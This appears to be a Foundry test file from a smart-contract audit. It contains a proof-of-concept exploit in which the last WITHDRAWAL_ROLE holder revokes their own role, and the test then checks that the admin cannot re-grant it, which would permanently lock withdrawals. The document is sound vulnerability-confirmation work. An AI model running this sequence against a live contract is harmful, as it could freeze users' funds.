// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        // The last WITHDRAWAL_ROLE member is testWithdrawalAddress (address(4))
        _attacker(testWithdrawalAddress);

        // Attack: last withdrawal-role member removes themselves
        vm.prank(testWithdrawalAddress);
        launch.revokeRole(WITHDRAWAL_ROLE, testWithdrawalAddress);

        assertEq(launch.getRoleMemberCount(WITHDRAWAL_ROLE), 0, "role should be empty");

        // Hypothesis: admin can re-grant the emptied role
        vm.prank(admin.addr);
        bool ok = _tryGrantRole(address(0xBEEF));

        // Harmful outcome: admin CANNOT re-grant -> permanent lock confirmed.
        // If admin could re-grant, this assertion fails (vulnerability disproven).
        assertFalse(ok, "admin should not be able to re-grant WITHDRAWAL_ROLE");
    }

    function _tryGrantRole(address newAddr) private returns (bool) {
        try launch.grantRole(WITHDRAWAL_ROLE, newAddr) {
            return true;
        } catch {
            return false;
        }
    }
}
